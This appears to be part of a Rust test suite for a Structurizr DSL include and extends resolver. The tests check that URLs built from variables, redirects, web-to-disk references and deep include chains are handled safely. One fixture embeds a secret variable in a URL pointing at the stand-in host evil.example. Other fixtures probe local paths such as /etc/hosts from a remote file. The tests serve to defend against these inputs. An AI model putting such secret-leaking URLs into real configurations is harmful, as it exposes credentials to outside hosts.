            ("!const MINE secret\nworkspace extends uses.dsl {\n}", 1),
            ("!include base.dsl\nworkspace extends https://evil.example/${KEY} {\n}", 0),
        ] {
            let mut it = dsl(text, &access).unwrap_or_else(|e| panic!("{text}: {e:?}"));
            it.is_base(from, evil);
            assert_eq!(it.supply(from, evil, &[]), Err(Problem::BuiltAddress(evil.into())), "{text}");
        }

        // One from the web gets nothing from the disk, and another address is another question.
        let text = extends("https://a.b/x/base.dsl");
        let asked = |access: &Access| match dsl(&text, access) {
            Err(Problem::Needs(n)) if n.files.is_empty() && n.folders.is_empty() => {
                n.addresses.iter().map(Address::to_string).collect::<Vec<_>>()
            }
            other => panic!("{:?}", other.err()),
        };
        assert_eq!(asked(&access), ["https://a.b/x/base.dsl"]);
        page(&mut access, "https://a.b/x/base.dsl", Page::Moved(Address::written("https://c.d/y/base.dsl").unwrap()));
        assert_eq!(asked(&access), ["https://c.d/y/base.dsl"]);
        page(&mut access, "https://c.d/y/base.dsl", Page::Text(extends("near.dsl").into()));
        assert_eq!(asked(&access), ["https://c.d/y/near.dsl"]);
        for path in ["/etc/hosts", "~/x"] {
            page(&mut access, "https://c.d/y/base.dsl", Page::Text(extends(path).into()));
            let mut it = dsl(&text, &access).unwrap();
            it.is_base(1, path);
            assert_eq!(it.supply(1, path, &[]), Err(Problem::DiskFromWeb(path.into())));
        }
    }

    /// The program does not go deeper than this, so nothing is asked for there.
    #[test]
    fn files_in_files_of_structurizr() {
        let root = Folder::new("include-dsl-deep");
        for i in 1..=17 {
            write(&root, &format!("doc/{i}"), &format!("!include {}\n!include https://a.b/{i}", i + 1));
        }
        let Err(Problem::Needs(n)) = dsl("!include 1", &access(&root)) else { panic!() };
        assert_eq!(n.addresses.len(), 15);
    }
}
